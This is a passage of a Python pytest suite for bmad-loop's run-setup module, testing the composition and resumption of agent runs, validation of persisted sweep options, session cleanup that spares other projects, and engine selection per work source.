    assert composed.engine.kwargs["only_ids"] is None
    assert composed.engine.kwargs["min_severity"] is None


def test_resume_sweeps_the_displaced_registry_and_reports_what_it_could_not_ask(
    tmp_path, monkeypatch, capsys
):
    """The resume's stale-session sweep reaches the registries the session may
    predate (psmux's name mutex spans registries, so a survivor there blocks the
    new session's create), and a registry it could not ask is journalled and
    warned about rather than folded into "nothing there".

    Ablate the `runs.kill_displaced_session` call in `compose_resume` and
    `swept` stays empty."""
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    state = RunState(run_id=RUN_ID, project=str(tmp_path), started_at="now", run_type="sweep")
    swept = []
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    def displaced(project, run_id):
        swept.append((project, run_id))
        return ["C:\\old: could not be listed: boom"]

    monkeypatch.setattr(runs, "kill_displaced_session", displaced)
    journal = Journal(run_dir)

    runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=journal,
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert swept == [(tmp_path, RUN_ID)]
    details = [
        e.get("detail")
        for e in journal.entries()
        if e.get("kind") == "displaced-session-not-cleared"
    ]
    assert details == ["C:\\old: could not be listed: boom"]
    assert "could not be listed: boom" in capsys.readouterr().err


class _SharedRegistryWithForeignR1:
    """A shared (honoured, #729) registry holding another project's tagged
    session under this run's name — just what the ownership gate reads."""

    def __init__(self, root):
        self._root = root
        self.killed: list[str] = []

    def has_registry_namespace(self):
        return True

    def registry_root(self):
        return self._root

    def session_name_key(self, name):
        return name

    def list_sessions_reporting(self, *, on_fault=None):
        return [runs.session_name(RUN_ID)]

    def session_options(self, _option):
        return {runs.session_name(RUN_ID): "0123456789abcdef"}

    def kill_session(self, name):
        self.killed.append(name)


def test_resume_leaves_another_projects_same_named_session_alone(tmp_path, monkeypatch, capsys):
    """Resume drops a stale agent session by name. In a registry shared with
    another project, `bmad-loop-<id>` may be that project's live session, and
    killing it would end its coding process: the real `runs.kill_session` gate
    refuses and says so.

    Ablate the gate in `runs.kill_session` and `mux.killed` holds the
    neighbour's session."""
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    state = RunState(run_id=RUN_ID, project=str(tmp_path), started_at="now", run_type="sweep")
    mux = _SharedRegistryWithForeignR1(str(tmp_path / "shared"))
    monkeypatch.setattr(runs, "get_multiplexer", lambda: mux)
    monkeypatch.setattr(runs, "_SETTLED_PROJECT", tmp_path)
    monkeypatch.setattr(runs, "kill_displaced_session", lambda _project, _run_id: [])

    runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert mux.killed == []
    assert "refused" in capsys.readouterr().err


def test_missing_sweep_options_requires_current_state_marker(tmp_path):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)

    assert runsetup.load_sweep_resume_options(run_dir).only_ids is None
    with pytest.raises(runsetup.SweepOptionsError, match="missing"):
        runsetup.load_sweep_resume_options(run_dir, required=True)


@pytest.mark.parametrize("contents", ["{}", '{"only": null}'])
def test_current_sweep_options_require_both_selector_fields(tmp_path, contents):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_text(contents, encoding="utf-8")

    with pytest.raises(runsetup.SweepOptionsError, match="selector field"):
        runsetup.load_sweep_resume_options(run_dir, required=True)

    assert runsetup.load_sweep_resume_options(run_dir).only_ids is None


@pytest.mark.parametrize(
    "contents",
    [
        "[]",
        "{",
        '{"only": "DW-1", "min_severity": null}',
        '{"only": ["DW-²"], "min_severity": null}',
        '{"only": null, "min_severity": "urgent"}',
        '{"only": ["DW-1"], "min_severity": "high"}',
    ],
    ids=["non-object", "invalid-json", "only-shape", "non-decimal-id", "severity-value", "both"],
)
def test_resume_refuses_malformed_selector_bearing_options(tmp_path, monkeypatch, contents):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_text(contents, encoding="utf-8")
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
        sweep_options_version=runsetup.SWEEP_OPTIONS_VERSION,
        sweep_options_digest=hashlib.sha256(contents.encode("utf-8")).hexdigest(),
    )
    killed = []
    monkeypatch.setattr(runs, "kill_session", lambda run_id: killed.append(run_id))

    with pytest.raises(runsetup.SweepOptionsError):
        runsetup.compose_resume(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            run_dir=run_dir,
            state=state,
            policy=policy_mod.loads(""),
            journal=Journal(run_dir),
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            sweep_engine_cls=_CapturingEngine,
        )

    assert killed == []


@pytest.mark.parametrize(
    "contents",
    ["[]", "{", '{"only": "DW-1", "min_severity": null}'],
    ids=["non-object", "invalid-json", "malformed-selector"],
)
def test_legacy_corrupt_sweep_options_resume_unrestricted(tmp_path, monkeypatch, contents):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_text(contents, encoding="utf-8")
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
    )
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    composed = runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert composed.engine.kwargs["only_ids"] is None
    assert composed.engine.kwargs["min_severity"] is None


@pytest.mark.parametrize("fault_site", ["open", "read"])
def test_legacy_unreadable_sweep_options_resume_unrestricted_but_current_refuses(
    tmp_path, monkeypatch, fault_site
):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    options_path = run_dir / "sweep.json"
    options_path.write_text("{}", encoding="utf-8")
    if fault_site == "open":
        real_open = os.open

        def denied_open(path, flags, *args, **kwargs):
            if Path(path) == options_path:
                raise PermissionError("denied in test")
            return real_open(path, flags, *args, **kwargs)

        monkeypatch.setattr(runsetup.os, "open", denied_open)
        message = "cannot be opened"
    else:

        def denied_read(*_args):
            raise OSError("denied")

        monkeypatch.setattr(runsetup.os, "read", denied_read)
        message = "cannot be read"

    assert runsetup.load_sweep_resume_options(run_dir).only_ids is None
    with pytest.raises(runsetup.SweepOptionsError, match=message):
        runsetup.load_sweep_resume_options(run_dir, required=True)


def test_resume_refuses_a_link_like_sweep_options_path(tmp_path, monkeypatch):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    options_path = run_dir / "sweep.json"
    options_path.write_text("{}", encoding="utf-8")
    monkeypatch.setattr(runsetup, "is_link_like", lambda path: path == options_path)

    with pytest.raises(runsetup.SweepOptionsError, match="link-like"):
        runsetup.load_sweep_resume_options(run_dir)


def test_resume_refuses_a_nonregular_existing_sweep_options_path(tmp_path, monkeypatch):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    (run_dir / "sweep.json").mkdir(parents=True)

    def windows_directory_open_refusal(*_args, **_kwargs):
        raise PermissionError("Windows refuses opening a directory")

    monkeypatch.setattr(runsetup.os, "open", windows_directory_open_refusal)

    with pytest.raises(runsetup.SweepOptionsError, match="regular file|cannot be opened"):
        runsetup.load_sweep_resume_options(run_dir)


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="host has no FIFO support")
def test_resume_refuses_a_fifo_sweep_options_path_without_blocking(tmp_path):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    os.mkfifo(run_dir / "sweep.json")

    with pytest.raises(runsetup.SweepOptionsError, match="regular file"):
        runsetup.load_sweep_resume_options(run_dir)


def test_resume_refuses_oversize_sweep_options(tmp_path):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_bytes(b" " * (runsetup._MAX_SWEEP_OPTIONS_BYTES + 1))

    with pytest.raises(runsetup.SweepOptionsError, match="exceeds"):
        runsetup.load_sweep_resume_options(run_dir)


def test_resume_refuses_non_utf8_sweep_options(tmp_path):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_bytes(b"{\xff}")

    with pytest.raises(runsetup.SweepOptionsError, match="UTF-8"):
        runsetup.load_sweep_resume_options(run_dir, required=True)

    assert runsetup.load_sweep_resume_options(run_dir).only_ids is None


@pytest.mark.parametrize("version", [-1, 1, runsetup.SWEEP_OPTIONS_VERSION + 1])
def test_resume_refuses_unsupported_sweep_options_version_before_mutation(
    tmp_path, monkeypatch, version
):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_text(
        json.dumps({"only": None, "min_severity": None}), encoding="utf-8"
    )
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
        sweep_options_version=version,
    )
    killed = []
    monkeypatch.setattr(runs, "kill_session", lambda run_id: killed.append(run_id))

    with pytest.raises(runsetup.SweepOptionsError, match="unsupported sweep options version"):
        runsetup.compose_resume(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            run_dir=run_dir,
            state=state,
            policy=policy_mod.loads(""),
            journal=Journal(run_dir),
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            sweep_engine_cls=_CapturingEngine,
        )

    assert killed == []


def test_resume_reconstructs_persisted_sweep_selectors(tmp_path, monkeypatch):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    options_text = json.dumps({"only": ["DW-3", "DW-1", "DW-3"], "min_severity": None})
    (run_dir / "sweep.json").write_text(options_text, encoding="utf-8")
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
        sweep_options_version=runsetup.SWEEP_OPTIONS_VERSION,
        sweep_options_digest=hashlib.sha256(options_text.encode("utf-8")).hexdigest(),
    )
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    composed = runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert composed.engine.kwargs["only_ids"] == ("DW-3", "DW-1")
    assert composed.engine.kwargs["min_severity"] is None


def test_resume_reconstructs_unicode_decimal_selector(tmp_path, monkeypatch):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    options_text = json.dumps({"only": ["DW-９"], "min_severity": None}, ensure_ascii=False)
    (run_dir / "sweep.json").write_text(options_text, encoding="utf-8")
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
        sweep_options_version=runsetup.SWEEP_OPTIONS_VERSION,
        sweep_options_digest=hashlib.sha256(options_text.encode("utf-8")).hexdigest(),
    )
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    composed = runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert composed.engine.kwargs["only_ids"] == ("DW-９",)


def test_resume_reconstructs_persisted_min_severity(tmp_path, monkeypatch):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    options_text = json.dumps({"only": None, "min_severity": "high"})
    (run_dir / "sweep.json").write_text(options_text, encoding="utf-8")
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
        sweep_options_version=runsetup.SWEEP_OPTIONS_VERSION,
        sweep_options_digest=hashlib.sha256(options_text.encode("utf-8")).hexdigest(),
    )
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    composed = runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert composed.engine.kwargs["only_ids"] is None
    assert composed.engine.kwargs["min_severity"] == "high"


def test_resume_refuses_replacing_targeted_options_with_valid_unrestricted_json(
    tmp_path, monkeypatch
):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    targeted = json.dumps({"only": ["DW-1"], "min_severity": None})
    (run_dir / "sweep.json").write_text(
        json.dumps({"only": None, "min_severity": None}), encoding="utf-8"
    )
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
        sweep_options_version=runsetup.SWEEP_OPTIONS_VERSION,
        sweep_options_digest=hashlib.sha256(targeted.encode("utf-8")).hexdigest(),
    )
    killed = []
    monkeypatch.setattr(runs, "kill_session", lambda run_id: killed.append(run_id))

    with pytest.raises(runsetup.SweepOptionsError, match="bound at launch"):
        runsetup.compose_resume(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            run_dir=run_dir,
            state=state,
            policy=policy_mod.loads(""),
            journal=Journal(run_dir),
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            sweep_engine_cls=_CapturingEngine,
        )

    assert killed == []


def test_legacy_run_does_not_inherit_selector_shaped_options(tmp_path, monkeypatch):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    (run_dir / "sweep.json").write_text(
        json.dumps({"only": ["DW-9"], "min_severity": None}), encoding="utf-8"
    )
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
    )
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    composed = runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

    assert composed.engine.kwargs["only_ids"] is None
    assert composed.engine.kwargs["min_severity"] is None


@pytest.mark.parametrize("run_type", ["run", "sweep"])
def test_composition_persists_the_code_root(tmp_path, run_type):
    """`RunState.repo_root` is written at launch and read back OUT OF PROCESS by
    `runs.rearm_escalation`, which has no `ProjectPaths` to consult — so the wiring
    from `paths.repo_root` into the state is the whole mechanism, and it is
    invisible everywhere the two roots coincide.

    Both composers, because they build the state independently: `compose_run` goes
    through `build_run_state` and `compose_sweep` constructs `RunState` inline, so
    one being wired says nothing about the other.

    Asserted on the PERSISTED state rather than the in-memory object: a re-arm
    reads `state.json` from a different process, so an in-memory-only value would
    satisfy an object assertion and still leave the consumer with nothing.

    Ablation: hardcode `repo_root=project` (or drop the argument) at either
    composer and that parametrization reddens alone.
    """
    paths = _split_root_paths(tmp_path)
    assert paths.repo_root != paths.project  # the fixture really does diverge

    if run_type == "run":
        composed = runsetup.compose_run(
            project=tmp_path,
            paths=paths,
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_AcceptingEngine,
            stories_engine_cls=_AcceptingEngine,
            trusted_config_digest="deadbeef",
        )
    else:
        # NOT `_run_compose_sweep`: that helper bakes in `_fake_paths`, whose two
        # roots coincide, so the sweep leg would compose without the divergence and
        # the assertion below would hold for the wrong reason.
        composed = runsetup.compose_sweep(
            project=tmp_path,
            paths=paths,
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="auto",
            make_adapters=_accepting_adapters,
            sweep_engine_cls=_AcceptingEngine,
            trusted_config_digest="deadbeef",
        )

    persisted = load_state(composed.run_dir)
    assert persisted.repo_root == str(paths.repo_root)
    assert persisted.code_root == paths.repo_root
    assert persisted.code_root != Path(persisted.project)


@pytest.mark.parametrize("run_type", ["run", "sweep"])
def test_composition_records_the_run_dir_mint_identity(tmp_path, monkeypatch, run_type):
    """DW-446: both composers persist the run dir's mint-time identity — the
    `(st_dev, st_ino)` of the claim `_claim_run_dir` took when it created the
    directory — as `RunState.run_dir_identity`, which the verify-stream pin compares
    against. Both, because `compose_run` goes through `build_run_state` and
    `compose_sweep` constructs `RunState` inline.

    Graded against the CLAIM, which is spied. Asserted on the persisted state.

    Ablation: drop `run_dir_identity=` at either composer and that parametrization
    reddens alone (None)."""
    claims: list[os.stat_result] = []
    real_claim = runsetup._claim_run_dir

    def spy_claim(run_dir):
        claim = real_claim(run_dir)
        claims.append(claim)
        return claim

    monkeypatch.setattr(runsetup, "_claim_run_dir", spy_claim)
    if run_type == "run":
        composed = runsetup.compose_run(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_AcceptingEngine,
            stories_engine_cls=_AcceptingEngine,
            trusted_config_digest="deadbeef",
        )
    else:
        composed = _run_compose_sweep(tmp_path, _accepting_adapters, engine_cls=_AcceptingEngine)

    (claim,) = claims
    persisted = load_state(composed.run_dir)
    assert persisted.run_dir_identity == (claim.st_dev, claim.st_ino)
    current = os.lstat(composed.run_dir)
    assert persisted.run_dir_identity == (current.st_dev, current.st_ino)


def test_claim_identity_is_none_for_a_zero_inode():
    """A zero inode carries no identity (it never matches), so it records None and
    the verify stream refuses. On the dir-fd arm that is unchanged; the win32 arm,
    which used to write through a zero-inode run dir, now refuses it (accepted
    2026-09-27)."""
    zero = os.stat_result((0o040755, 0, 5, 0, 0, 0, 0, 0, 0, 0))
    assert runsetup._claim_identity(zero) is None
    real = os.stat_result((0o040755, 9, 5, 0, 0, 0, 0, 0, 0, 0))
    assert runsetup._claim_identity(real) == (5, 9)


@pytest.mark.parametrize("composer", ["run", "resume"])
def test_story_compositions_wire_the_retro_adapter(tmp_path, monkeypatch, composer):
    """DW-389: `compose_run` and the story branch of `compose_resume` hand the
    engine the `retro` role's own adapter, so an `[adapter.retro]` override drives
    the auto-retrospective session rather than silently falling back to dev.

    Ablation: drop `retro_adapter=adapters["retro"]` from either composer and that
    parametrization reddens alone (the kwarg is then absent)."""
    built = {role: object() for role in runsetup.ROLES}

    def make_adapters(*_a, **_k):
        return dict(built)

    if composer == "run":
        composed = runsetup.compose_run(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=make_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            trusted_config_digest="deadbeef",
        )
    else:
        run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
        run_dir.mkdir(parents=True)
        monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)
        composed = runsetup.compose_resume(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            run_dir=run_dir,
            state=RunState(run_id=RUN_ID, project=str(tmp_path), started_at="now"),
            policy=policy_mod.loads(""),
            journal=Journal(run_dir),
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=make_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            sweep_engine_cls=_CapturingEngine,
        )

    assert composed.engine.kwargs["retro_adapter"] is built["retro"]
    assert composed.engine.kwargs["adapter"] is built["dev"]


class _SprintCapturingEngine(_CapturingEngine):
    """`engine_cls` stand-in distinguishable from the stories one by type."""


class _StoriesCapturingEngine(_CapturingEngine):
    """`stories_engine_cls` stand-in distinguishable from the sprint one by type."""


class _TicketsCapturingEngine(_CapturingEngine):
    """`tickets_engine_cls` stand-in distinguishable from the other two by type."""


# The kwargs both story composers hand either engine class; the stories class
# additionally receives `spec_folder`.
_STORY_ENGINE_KWARGS = {
    "paths",
    "policy",
    "adapter",
    "review_adapter",
    "retro_adapter",
    "run_dir",
    "journal",
    "state",
    "max_stories",
    "epic_filter",
    "story_filter",
    "sweep_factory",
    "plugin_grants",
}


def _compose_run_for_source(project, *, source, spec_folder):
    """The one `compose_run` call the per-source pin makes — kept in a single
    helper so a signature change to `compose_run` is a one-line edit."""
    return runsetup.compose_run(
        project=project,
        paths=_fake_paths(project),
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        epic_filter=None,
        story_filter=None,
        max_stories=None,
        source=source,
        spec_folder=spec_folder,
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_SprintCapturingEngine,
        stories_engine_cls=_StoriesCapturingEngine,
        tickets_engine_cls=_TicketsCapturingEngine,
        trusted_config_digest="deadbeef",
    )


@pytest.mark.parametrize(
    ("source", "pinned"),
    [("tickets", True), ("sprint-status", False), ("stories", False)],
)
def test_build_run_state_pins_initiative_for_tickets_only(tmp_path, source, pinned):
    """A tickets run records the active initiative and its folder, which its tree
    reads compare against the live config; every other source records them
    empty, so a v6 state is unchanged. Ablation (performed): stamp the pins for
    every source and the sprint and stories rows FAIL; drop the stamp and the
    tickets row FAILS."""
    state = runsetup.build_run_state(
        run_id=RUN_ID,
        project=tmp_path,
        repo_root=tmp_path,
        policy=policy_mod.loads(""),
        epic_filter=None,
        story_filter=None,
        max_stories=None,
        source=source,
        spec_folder="",
        trusted_config_digest="deadbeef",
        run_dir_identity=None,
        initiative="shop",
        initiative_folder=str(tmp_path / "_bmad-output" / "shop"),
    )

    expected = ("shop", str(tmp_path / "_bmad-output" / "shop")) if pinned else ("", "")
    assert (state.initiative, state.initiative_folder) == expected


def test_build_run_state_stamps_a_recut_workers_carry(tmp_path):
    """A worker seeded from a re-cut placeholder (`WorkerSeed.from_parent`)
    carries its earlier spend into its state (`worker_carry`); a first dispatch
    seeds none. Ablation (performed): drop the `worker_carry` stamp in
    `build_run_state` and the re-cut row FAILS."""
    from bmad_loop.model import RunState, StoryTask, TokenUsage
    from bmad_loop.workerrun import WorkerSeed

    parent = RunState(run_id="coord", project=str(tmp_path), started_at="now", target_branch="main")
    parent.tasks["1.1"] = StoryTask(story_key="1.1", epic=0)
    spent = StoryTask(story_key="1.1", epic=0, tokens=TokenUsage(input_tokens=7))
    for placeholder, carried in ((parent.tasks["1.1"], None), (spent.recut_placeholder("r"), 7)):
        parent.tasks["1.1"] = placeholder
        seed = WorkerSeed.from_parent(parent, unit="1.1", base="b" * 40, slot=1, slots=2)
        state = runsetup.build_run_state(
            run_id=RUN_ID,
            project=tmp_path,
            repo_root=tmp_path,
            policy=policy_mod.loads(""),
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="tickets",
            spec_folder="",
            trusted_config_digest="deadbeef",
            run_dir_identity=None,
            worker=seed,
        )
        if carried is None:
            assert seed.carry is None and state.worker_carry is None
        else:
            assert state.worker_carry == seed.carry
            assert state.worker_carry is not None
            assert state.worker_carry["tokens"]["input_tokens"] == carried


def _build_run_state_for_source(project, *, source, spec_folder):
    """The one `build_run_state` call the per-source pin makes (see above)."""
    return runsetup.build_run_state(
        run_id=RUN_ID,
        project=project,
        repo_root=project,
        policy=policy_mod.loads(""),
        epic_filter=None,
        story_filter=None,
        max_stories=None,
        source=source,
        spec_folder=spec_folder,
        trusted_config_digest="deadbeef",
        run_dir_identity=None,
    )


@pytest.mark.parametrize(
    ("source", "engine_type", "extra_kwargs", "persisted_folder"),
    [
        ("sprint-status", _SprintCapturingEngine, set(), ""),
        ("stories", _StoriesCapturingEngine, {"spec_folder"}, "epic-1"),
        ("tickets", _TicketsCapturingEngine, set(), ""),
    ],
    ids=["sprint", "stories", "tickets"],
)
def test_compose_run_engine_class_per_source(
    tmp_path, source, engine_type, extra_kwargs, persisted_folder
):
    """Characterization pin for the WorkSource refactor: `compose_run` builds
    `engine_cls` for a sprint launch, `stories_engine_cls` (plus `spec_folder`)
    for a stories launch and `tickets_engine_cls` for a tickets launch, stamping `source` / `spec_folder` on the state — in
    memory, on disk, and on the `run-start` journal row. `build_run_state` drops a
    spec folder handed to a sprint launch (persists "")."""
    composed = _compose_run_for_source(tmp_path, source=source, spec_folder="epic-1")

    assert type(composed.engine) is engine_type
    assert set(composed.engine.kwargs) == _STORY_ENGINE_KWARGS | extra_kwargs
    if source == "stories":
        assert composed.engine.kwargs["spec_folder"] == "epic-1"
    assert composed.engine.kwargs["state"] is composed.state
    assert (composed.state.source, composed.state.spec_folder) == (source, persisted_folder)
    persisted = load_state(composed.run_dir)
    assert (persisted.source, persisted.spec_folder) == (source, persisted_folder)
    (start,) = [e for e in composed.journal.entries() if e["kind"] == "run-start"]
    assert start["source"] == source

    state = _build_run_state_for_source(tmp_path, source=source, spec_folder="epic-1")
    assert (state.source, state.spec_folder) == (source, persisted_folder)


def test_compose_run_journal_is_pinned_to_the_claimed_identity(tmp_path):
    """The composer pins its journal to the `RunState` carrying the claimed run-dir
    identity, built FIRST so the pin exists before any row: the journal writes no
    `journal-unpinned` notice and `run-start` stays the run's first row.

    Ablation: build `Journal(run_dir)` bare and `journal.pin is state` reddens; pin it
    to a record-less state and the first row is the notice instead."""
    composed = _compose_run_for_source(tmp_path, source="sprint-status", spec_folder="")

    assert composed.journal.pin is composed.state
    assert composed.state.run_dir_identity is not None
    kinds = [e["kind"] for e in composed.journal.entries()]
    assert kinds[0] == "run-start"
    assert "journal-unpinned" not in kinds


def test_compose_run_stamps_the_launch_grant_set(tmp_path):
    """A launch stamps the digest of the grant set it was handed beside its config
    baseline, so a parallel worker it spawns can refuse a store that moved since.

    Ablation (performed): drop the `write_trusted_grants_digest` call in
    `compose_run` -> the stamp read back (None, None) and this FAILED."""
    from bmad_loop.plugins.grants import GrantSet, grants_digest

    composed = _compose_run_for_source(tmp_path, source="sprint-status", spec_folder="")

    stamp = runs.read_trusted_grants_digest(tmp_path, composed.run_id)
    assert stamp == (grants_digest(GrantSet.empty()), None)


def test_compose_run_tickets_builds_tickets_engine(project_v7):
    """A tickets launch with no injected class builds the real `TicketsEngine`
    on the v7 sandbox, pinned to the active initiative — and a resume of that
    run selects the same class from the persisted source. Ablation (performed):
    drop the tickets arm of `_engine_cls_for` and the sprint `Engine` is built —
    this FAILS; flip `TRAITS["tickets"].runnable` back and both launches refuse."""
    from bmad_loop.adapters.mock import MockAdapter
    from bmad_loop.engine import Engine
    from bmad_loop.stories_engine import StoriesEngine
    from bmad_loop.tickets_engine import TicketsEngine

    paths = bmadconfig.load_paths(project_v7.project, want_tickets=True)
    composed = runsetup.compose_run(
        project=project_v7.project,
        paths=paths,
        policy=policy_mod.loads('[stories]\nsource = "tickets"\n'),
        run_id=RUN_ID,
        epic_filter=None,
        story_filter=None,
        max_stories=None,
        source="tickets",
        spec_folder="",
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=lambda *_a, **_k: {role: MockAdapter([]) for role in runsetup.ROLES},
        engine_cls=Engine,
        stories_engine_cls=StoriesEngine,
        trusted_config_digest="deadbeef",
    )

    assert type(composed.engine) is TicketsEngine
    persisted = load_state(composed.run_dir)
    assert (persisted.source, persisted.initiative) == ("tickets", project_v7.initiative)
    assert persisted.initiative_folder == str(paths.initiative_folder)
    assert runsetup._engine_cls_for(
        persisted.source, "", engine_cls=Engine, stories_engine_cls=StoriesEngine
    ) == (TicketsEngine, {})


@pytest.mark.parametrize(("source", "error"), [("bogus", worksource.UnknownSource)])
def test_compose_resume_refuses_a_source_it_cannot_drive(tmp_path, monkeypatch, source, error):
    """`compose_resume` refuses a persisted story run whose source this version
    cannot drive — unknown to the registry (a newer bmad-loop wrote it), or
    registered but not runnable yet — before any side effect: no session kill,
    no adapters, no journal row. It used to rebuild an unknown source as a sprint
    run.

    Ablation (performed): restoring the sprint fallback in `_engine_cls_for` turns
